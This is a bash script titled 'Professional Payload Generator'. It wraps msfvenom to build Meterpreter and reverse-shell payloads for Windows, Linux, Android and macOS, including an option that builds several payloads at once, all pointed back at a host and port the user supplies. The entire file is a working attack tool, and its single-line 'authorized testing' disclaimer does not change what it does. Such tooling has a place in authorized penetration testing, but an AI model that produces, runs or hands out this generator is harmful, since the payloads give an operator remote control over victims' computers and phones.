#!/bin/bash

# =============================================
# Professional Payload Generator Script
# Version: 2.0
# Author: Security Team
# Description: Advanced payload creation tool
# =============================================

# Text formatting and colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color
BOLD='\033[1m'
UNDERLINE='\033[4m'

# Function to display header
display_header() {
    clear
    echo -e "${PURPLE}"
    echo "╔══════════════════════════════════════════════════════════════╗"
    echo "║                   PROFESSIONAL PAYLOAD GENERATOR            ║"
    echo "║                        Version 2.0                          ║"
    echo "╚══════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
}

# Function to check if msfvenom is installed
check_dependencies() {
    if ! command -v msfvenom &> /dev/null; then
        echo -e "${RED}❌ ERROR: msfvenom is not installed or not in PATH${NC}"
        echo -e "${YELLOW}Please install Metasploit Framework first.${NC}"
        exit 1
    fi
}

# Function to validate IP address
validate_ip() {
    local ip=$1
    if [[ $ip =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
        return 0
    else
        return 1
    fi
}

# Function to validate port
validate_port() {
    local port=$1
    if [[ $port =~ ^[0-9]+$ ]] && [ $port -ge 1 ] && [ $port -le 65535 ]; then
        return 0
    else
        return 1
    fi
}

# Function to get user input with validation
get_valid_input() {
    local prompt=$1
    local validation_func=$2
    local error_msg=$3
    local input=""
    
    while true; do
        read -p "$prompt" input
        if $validation_func "$input"; then
            echo "$input"
            break
        else
            echo -e "${RED}❌ $error_msg${NC}"
        fi
    done
}

# Function to display payload options
display_payload_options() {
    echo -e "${CYAN}${BOLD}Available Payload Options:${NC}"
    echo -e "${BLUE}┌────────────────────────────────────────────────────────────┐${NC}"
    echo -e "${BLUE}│ 1 : Windows Meterpreter Reverse TCP (EXE)                 │${NC}"
    echo -e "${BLUE}│ 2 : Windows Meterpreter Reverse HTTP (EXE)                │${NC}"
    echo -e "${BLUE}│ 3 : Linux Meterpreter Bind TCP x86 (ELF)                  │${NC}"
    echo -e "${BLUE}│ 4 : Linux Meterpreter Reverse TCP x64 (ELF)               │${NC}"
    echo -e "${BLUE}│ 5 : BASH Reverse Shell (Raw)                              │${NC}"
    echo -e "${BLUE}│ 6 : Python Reverse Shell (Raw)                            │${NC}"
    echo -e "${BLUE}│ 7 : Windows Reverse Shell (PowerShell)                    │${NC}"
    echo -e "${BLUE}│ 8 : Android Meterpreter Reverse TCP (APK)                 │${NC}"
    echo -e "${BLUE}│ 9 : macOS Reverse Shell (Mach-O)                          │${NC}"
    echo -e "${BLUE}│ 10: Generate All Common Payloads                          │${NC}"
    echo -e "${BLUE}│ 0 : Exit Generator                                        │${NC}"
    echo -e "${BLUE}└────────────────────────────────────────────────────────────┘${NC}"
}

# Function to generate payload with error handling
generate_payload() {
    local payload_name=$1
    local msfvenom_command=$2
    local output_file=$3
    
    echo -e "${YELLOW}⏳ Generating $payload_name...${NC}"
    
    if eval $msfvenom_command; then
        echo -e "${GREEN}✅ Payload successfully created: $output_file${NC}"
        # Display file information
        if [ -f "$output_file" ]; then
            file_size=$(du -h "$output_file" | cut -f1)
            echo -e "${CYAN}📊 File size: $file_size${NC}"
        fi
    else
        echo -e "${RED}❌ Failed to generate $payload_name${NC}"
        return 1
    fi
}

# Function to create output directory
create_output_dir() {
    local timestamp=$(date +"%Y%m%d_%H%M%S")
    local output_dir="payloads_${timestamp}"
    
    mkdir -p "$output_dir"
    echo "$output_dir"
}

# Main execution function
main() {
    display_header
    check_dependencies
    
    echo -e "${GREEN}${BOLD}Payload creation sequence initialized...${NC}"
    echo -e "${YELLOW}Legal Disclaimer: Use this tool only for authorized testing.${NC}"
    echo ""
    
    # Get user input with validation
    LHOST=$(get_valid_input "Enter LHOST (IP address): " validate_ip "Invalid IP address format")
    LPORT=$(get_valid_input "Enter LPORT (1-65535): " validate_port "Invalid port number")
    
    echo ""
    display_payload_options
    
    while true; do
        echo ""
        read -p "Enter your choice (0-10): " choice
        
        case $choice in
            1)
                output_dir=$(create_output_dir)
                generate_payload "Windows Meterpreter Reverse TCP" \
                    "msfvenom -p windows/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o ${output_dir}/windows_reverse_tcp.exe" \
                    "${output_dir}/windows_reverse_tcp.exe"
                ;;
            2)
                output_dir=$(create_output_dir)
                generate_payload "Windows Meterpreter Reverse HTTP" \
                    "msfvenom -p windows/meterpreter/reverse_http LHOST=$LHOST LPORT=$LPORT HttpUserAgent='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' -f exe -o ${output_dir}/windows_reverse_http.exe" \
                    "${output_dir}/windows_reverse_http.exe"
                ;;
            3)
                output_dir=$(create_output_dir)
                generate_payload "Linux Meterpreter Bind TCP x86" \
                    "msfvenom -p linux/x86/meterpreter/bind_tcp RHOST=$LHOST LPORT=$LPORT -f elf -o ${output_dir}/linux_bind_tcp.elf" \
                    "${output_dir}/linux_bind_tcp.elf"
                ;;
            4)
                output_dir=$(create_output_dir)
                generate_payload "Linux Meterpreter Reverse TCP x64" \
                    "msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o ${output_dir}/linux_reverse_tcp.elf" \
                    "${output_dir}/linux_reverse_tcp.elf"
                ;;
            5)
                output_dir=$(create_output_dir)
                generate_payload "BASH Reverse Shell" \
                    "msfvenom -p cmd/unix/reverse_bash LHOST=$LHOST LPORT=$LPORT -f raw -o ${output_dir}/bash_reverse.sh" \
                    "${output_dir}/bash_reverse.sh"
                ;;
            6)
                output_dir=$(create_output_dir)
                generate_payload "Python Reverse Shell" \
                    "msfvenom -p cmd/unix/reverse_python LHOST=$LHOST LPORT=$LPORT -f raw -o ${output_dir}/python_reverse.py" \
                    "${output_dir}/python_reverse.py"
                ;;
            7)
                output_dir=$(create_output_dir)
                generate_payload "Windows PowerShell Reverse Shell" \
                    "msfvenom -p windows/powershell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f raw -o ${output_dir}/powershell_reverse.ps1" \
                    "${output_dir}/powershell_reverse.ps1"
                ;;
            8)
                output_dir=$(create_output_dir)
                generate_payload "Android Meterpreter Reverse TCP" \
                    "msfvenom -p android/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f apk -o ${output_dir}/android_reverse.apk" \
                    "${output_dir}/android_reverse.apk"
                ;;
            9)
                output_dir=$(create_output_dir)
                generate_payload "macOS Reverse Shell" \
                    "msfvenom -p osx/x86/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f macho -o ${output_dir}/macos_reverse.macho" \
                    "${output_dir}/macos_reverse.macho"
                ;;
            10)
                output_dir=$(create_output_dir)
                echo -e "${CYAN}${BOLD}Generating all common payloads in directory: $output_dir${NC}"
                
                # Generate multiple payloads
                generate_payload "Windows Reverse TCP" \
                    "msfvenom -p windows/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o ${output_dir}/windows_reverse.exe" \
                    "${output_dir}/windows_reverse.exe"
                
                generate_payload "Linux Reverse TCP" \
                    "msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o ${output_dir}/linux_reverse.elf" \
                    "${output_dir}/linux_reverse.elf"
                
                generate_payload "Python Reverse Shell" \
                    "msfvenom -p python/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f raw -o ${output_dir}/python_reverse.py" \
                    "${output_dir}/python_reverse.py"
                
                generate_payload "Windows PowerShell" \
                    "msfvenom -p windows/powershell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f psh -o ${output_dir}/powershell_reverse.ps1" \
                    "${output_dir}/powershell_reverse.ps1"
                
                echo -e "${GREEN}✅ All payloads generated in: $output_dir${NC}"
                ;;
            0)
                echo -e "${GREEN}👋 Thank you for using Professional Payload Generator!${NC}"
                echo -e "${YELLOW}Remember: With great power comes great responsibility.${NC}"
                exit 0
                ;;
            *)
                echo -e "${RED}❌ Invalid choice. Please select a valid option (0-10).${NC}"
                ;;
        esac
        
        # Ask if user wants to generate another payload
        echo ""
        read -p "Generate another payload? (y/n): " continue_choice
        if [[ ! $continue_choice =~ ^[Yy]$ ]]; then
            echo -e "${GREEN}👋 Session terminated. Stay secure!${NC}"
            break
        fi
        
        display_payload_options
    done
}

# Error handling and script execution
trap 'echo -e "${RED}Script interrupted by user. Exiting...${NC}"; exit 1' INT TERM

# Check if script is run with bash
if [ -z "$BASH_VERSION" ]; then
    echo -e "${RED}Error: Please run this script with bash${NC}"
    exit 1
fi

# Run main function
main "$@"
